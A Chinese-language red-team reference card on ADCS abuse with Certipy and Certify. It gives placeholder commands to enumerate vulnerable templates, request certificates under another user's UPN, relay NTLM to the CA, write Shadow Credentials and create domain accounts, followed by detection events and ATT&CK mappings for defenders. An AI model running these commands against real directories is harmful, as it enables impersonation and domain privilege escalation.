# ADCS 枚举与利用（R-IDN-10）

- 服务：Active Directory Certificate Services（ADCS）模板、CA、证书申请与目录/票据认证操作、ADCS NTLM 中继与测试账户管理 ｜ 端口：389/tcp、636/tcp、80/tcp、443/tcp、135/tcp、445/tcp ｜ 动作：用 Certify 枚举易受攻击模板并申请证书、用 Certipy 中继到 ADCS HTTP/RPC 端点、创建/删除测试账户、用证书做 LDAP/Kerberos 认证、读取和管理 Shadow Credentials 与 CA 模板 ｜ 工具：`Certify.exe`（Certify 2.0.0）、`certipy-ad`（Certipy v5.1.0） ｜ 适用系统与版本：Windows 10/11 与 .NET 4.7.2（Certify 2.0.0，提交 `ce9a4d27`，官方不发布二进制）；Kali GNU/Linux Rolling（Certipy v5.1.0，命令名仅 `certipy-ad`，没有 `certipy` 别名） ｜ 前提：明确授权的 ADCS/AD 靶场；有效域账号或已有证书；具有查询/申请/管理权限；Certify 需自行编译；`relay` 需要可控 NTLM 认证源与允许 NTLM 的 ADCS HTTP/RPC 端点；`account create/delete` 会修改目录，只在专用测试对象上执行 ｜ 占位符：`<USER>`、`<DOMAIN>`、`<PASSWORD>`、`<DC_IP>`、`<OUTPUT_PREFIX>`、`<CA>`、`<CA_NAME>`、`<CA_HOST>`、`<TEMPLATE>`、`<TARGET_UPN>`、`<PFX_FILE>`、`<TARGET_ACCOUNT>`、`<IFACE>`、`<NEW_ACCOUNT>`、`<NEW_PASSWORD>` ｜ 证据状态：文档核对（原卡）；文档核对（R-KALI-182 补写）

## 枚举模板与 CA

`certipy-ad find -u '<USER>@<DOMAIN>' -p '<PASSWORD>' -dc-ip <DC_IP> -stdout -vulnerable`
条件：已授权测试域账号，需要快速筛查 ESC 类易受攻击模板和证书服务配置时使用。
作用：通过 LDAP 查询 ADCS 配置，输出易受攻击模板、CA、权限与 ESC 条件说明；若模板显示不可用或权限不足，应结合普通模板查询结果复核。

`certipy-ad find -u '<USER>@<DOMAIN>' -p '<PASSWORD>' -dc-ip <DC_IP> -output <OUTPUT_PREFIX> -json`
条件：需要保留完整枚举结果、供离线分析和复核模板字段时使用。
作用：将完整 JSON/文本结果输出到 `<OUTPUT_PREFIX>` 开头的文件；结果包含模板、CA、ACL 与 ESC 线索，属于敏感测试数据，应限制保存位置和访问权限。

`certipy-ad ca -u '<USER>@<DOMAIN>' -p '<PASSWORD>' -dc-ip <DC_IP> -ca <CA_NAME> -list-templates`
条件：已定位目标 CA，并且当前账号有查询 CA 模板配置的权限时使用。
作用：列出指定 CA 发布的模板；失败时检查 CA 名称、CA 服务可达性与认证权限。

## 申请证书与认证

`certipy-ad req -u '<USER>@<DOMAIN>' -p '<PASSWORD>' -dc-ip <DC_IP> -ca <CA_NAME> -template <TEMPLATE> -upn '<TARGET_UPN>'`
条件：仅在明确授权测试模板滥用路径（例如可申请高权限 UPN 的证书）时使用。
作用：向 `<CA_NAME>` 的指定模板提交证书请求并写入 `<TARGET_UPN>` 的 UPN；模板权限、申请审批和约束条件由 CA 策略决定，成功后会生成 PFX 文件。

`certipy-ad auth -pfx <PFX_FILE> -dc-ip <DC_IP> -ldap-shell`
条件：已获得合法授权测试证书，需要验证证书到的 Kerberos 或 LDAP 认证能力时使用。
作用：使用 PFX 证书认证并尝试进入 LDAP shell；证书口令按 `certipy-ad auth -h` 的交互提示提供，不把敏感口令写入命令行历史。认证结果取决于证书模板、PKINIT 配置与账号权限。

## Shadow Credentials 与配置读取

`certipy-ad shadow auto -u '<USER>@<DOMAIN>' -p '<PASSWORD>' -account <TARGET_ACCOUNT> -dc-ip <DC_IP>`
条件：明确授权测试 `msDS-KeyCredentialLink` 写入路径，且当前账号对目标账户或所属对象有写权限时使用。
作用：尝试为目标账户写入临时密钥凭据并走申请证书/PKINIT 流程；使用后应在授权范围内清理，并检查目标对象属性变化和目录日志。

`certipy-ad shadow list -u '<USER>@<DOMAIN>' -p '<PASSWORD>' -account <TARGET_ACCOUNT> -dc-ip <DC_IP>`
条件：只读检查目标账户是否存在 `msDS-KeyCredentialLink` 时使用。
作用：读取目标账户的 Shadow Credentials 条目，用于确认配置或验证清理结果；无写权限时仍可能可读，读取不到不能直接断定不存在。

## Certify 模板枚举与申请（R-KALI-182 补写）

Certify 2.0.0 使用动词式子命令，1.x 的 `find` 与 `/altname` 参数已不再适用；执行前用 `Certify.exe --help` 或对应子命令确认版本。

`Certify.exe enum-templates --filter-enabled --filter-vulnerable`
条件：已编译 Certify 2.0.0（.NET 4.7.2）的授权 Windows 主机，账号可读取 ADCS 模板/CA 配置；仅在隔离靶场使用。
作用：枚举证书模板并按启用/易受攻击过滤；`--ca SERVER\CA-NAME`、`--template`、`--domain`、`--ldap-server`、`--username`/口令可限定查询与绑定，`--current-user`/`--target-user` 用于标记可利用性；输出中的模板与 ESC 线索需回到 CA/模板 ACL 复核。

`Certify.exe request --ca '<CA>' --template '<TEMPLATE>' --upn '<TARGET_UPN>'`
条件：已通过授权枚举确认模板可注册且允许目标 SAN，仅在专用测试账户/主机上验证时使用；不要对真实用户签发。
作用：`--ca`（`SERVER\CA-NAME`）与 `--template` 必填；`--upn`/`--dns`/`--sid`/`--email` 指定 SAN，`--output-pem` 输出 PEM，`--web` 走 Web Enrollment，`--install` 安装到当前存储；申请是否成功受模板 ACL、审批、CA 策略与主体映射限制。

## Certipy 中继与账户管理（R-KALI-182 补写）

`certipy-ad relay -target http://<CA_HOST> -ca <CA_NAME> -template <TEMPLATE> -interface <IFACE> -port 445`
条件：授权 ADCS 靶场、存在可控的 NTLM 认证源，且 CA HTTP/Web Enrollment（ESC8）或 RPC（ESC11）允许中继；绑定 445 需要 root/特权端口。
作用：监听 SMB 并把 NTLM 认证中继到 CA 端点，`http://` 用于 ESC8、`rpc://` 用于 ESC11；`-ca` 仅 RPC/ESC11 必需，`-template` 省略时按账户是否以 `$` 结尾选 Machine/User，`-upn`/`-dns`/`-sid` 指定 SAN，`-out` 保存 PFX；`-forever`/`-no-skip` 控制持续监听与重复目标。

`certipy-ad account create -u <USER> -p <PASSWORD> -dc-ip <DC_IP> -user '<NEW_ACCOUNT>$' -pass '<NEW_PASSWORD>'`
条件：授权靶场且当前账号有 LDAP 写权限；只创建可识别、可清理的测试账户，口令不写入 shell 历史或报告。
作用：在默认 `CN=Computers` 或 `-group` 指定位置创建账户；`-user` 必填，`-pass` 设置口令，`-dns`/`-spns`/`-upn` 可设置属性；记录账户 DN 供后续删除。

`certipy-ad account delete -u <USER> -p <PASSWORD> -dc-ip <DC_IP> -user '<NEW_ACCOUNT>$'`
条件：仅删除本次测试创建、已确认无业务依赖的账户；删除前核对 DN 与创建记录。
作用：删除指定测试账户并输出结果；该子命令没有 `-no-confirm`，执行前人工确认；删除后复查目录与审计日志。

## 预期输出与失败分支

- `certipy-ad: command not found`：本机 v5.1.0 只提供 `certipy-ad` 命令；不要使用旧文档中的 `certipy` 别名，可用 `certipy-ad --help` 核对子命令。
- LDAP 连接失败、`Signing required` 或通道绑定错误：检查 DC IP、LDAPS 端口与 LDAP 签名/通道绑定策略；只有在目标允许时才可能中继或匿名查询。
- 模板不可用或未显示 ESC：首先确认账号有读取模板权限、模板已由 CA 发布、目标域名与 `-dc-ip` 匹配；再用 `find -vulnerable` 与不带筛选的 `find` 对照。
- `req` 失败（权限不足、模板禁用、需要审批、CA 拒绝）：记录 CA 返回的失败原因，不绕过 CA 审批；证书签发受模板 ACL、发行要求与 CA 策略约束。
- 证书认证失败：核对 PFX 口令、证书 EKU、UPN/SID、时间有效性与 PKINIT 配置；不要把证书文件存在等同于认证成功。
- Shadow 操作报权限不足或属性不可写：检查账号对目标对象的 ACL 及 `msDS-KeyCredentialLink` 写入权限；未授权时停止并报告失败分支。
- Certify 报未知命令/参数：2.0.0 使用 `enum-templates` 与 `request --upn`，1.x 的 `find /vulnerable`、`/altname` 已不适用；先执行 `Certify.exe --help` 核对版本，不要混用两套语法。
- Certify 无二进制或运行时报 .NET 错误：官方不发布 release 二进制，需要按 README 用 Visual Studio/.NET 4.7.2 编译；`--ca` 格式是 `SERVER\CA-NAME`，不是仅 CA 名。
- `enum-templates` 未显示易受攻击模板：可能是权限不足、CA 未发布、筛选条件过严或模板本身已修复；用不带 `--filter-vulnerable` 的结果对照，不能据此断定无风险。
- `request` 被拒：模板 ACL、审批、CA 策略、UPN/SID 映射或主体不匹配都可能失败；不要绕过审批或改用未授权模板。
- `relay` 失败：445 绑定需要特权/root，目标可能禁用 NTLM、启用 EPA/channel binding，或 RPC 模式缺少 `-ca`；模板权限不足也会导致无证书，失败不等于中继链不可用。
- `account create/delete` 失败：检查 LDAP 写权限、目标 DN/`-group`、账户是否已存在；只删除本次创建对象，`$` 机器账户名在 shell 中要加引号避免展开。

## 对应检测观测

- DC/CA 审计：证书模板修改（CA 日志与目录 5136）、证书申请/颁发失败与成功事件；关注异常模板、异常 UPN/SID 和证书请求来源。
- 目录：`msDS-KeyCredentialLink` 属性写入、对象属性读取与 ACL 变更；ADCS 中继常伴随 LDAP 绑定失败、Kerberos PKINIT 认证与 4768/4769 异常。
- Windows 事件：CA 的 `Microsoft-Windows-CertificateServices-Client` 与 `CertificationAuthority` 日志、4886/4887 等证书请求事件、账户登录与证书映射事件。
- 网络侧：短时间内大量 LDAP 查询、证书申请流量、LDAPS/HTTP 证书注册端点访问；针对异常 CA 管理接口的访问应纳入监控。
- Certify/Certipy 新增行为：`Certify.exe enum-templates`/`request` 的进程与命令行、Certipy `relay` 的 445 监听与到 CA 的 HTTP/RPC 连接、`account create/delete` 的目录对象创建/删除；证书申请对应 CA 4886/4887，目录变更对应 5136/5137、4720/4726/4741/4742。ADCS 检测映射见 [ADCS滥用检测](../../检查卡/ADCS滥用检测.md) 与 [ADCS_ESC](../../ActiveDirectory攻击面/ADCS_ESC/README.md)。
- ATT&CK：证书滥用对应 T1649（Steal or Forge Authentication Certificates），ADCS NTLM 中继对应 T1557（Adversary-in-the-Middle），创建测试账户对应 T1136.002（Create Account: Domain Account）。

## 来源与许可

- Certipy v5.1.0 `certipy-ad find/req/auth/ca/shadow/template/relay/account/cert -h` 输出（本机核对）；ADCS ESC 条件参考公开 ADCS 安全研究与 Microsoft Learn 的证书服务文档；Certipy 许可按上游仓库执行。本文仅用于授权 ADCS 靶场。
- R-KALI-182 补写（`文档核对`）：Certify 2.0.0（提交 `ce9a4d27d2f18d391c141ebdc8cb82fa5f6b88e3`，2026-09-30，BSD-3-Clause，.NET 4.7.2，官方不发布二进制）的 `Program.cs` 版本与 `Commands/EnumTemplates.cs`（`enum-templates`、`--filter-enabled`/`--filter-vulnerable`）、`Commands/CertRequest.cs`（`request --ca/--template/--upn/--dns/--sid`）；Certipy v5.1.0（提交 `e916eefe`）的 `certipy/commands/parsers/relay.py`（`-target`/`-ca`/`-template`/`-upn`/`-interface`/`-port`）与 `account.py`（`create/read/update/delete`、`-user`/`-pass`）。未运行 Certify 或 Certipy，未签发/中继真实证书。取得 2027-01-01 UTC。
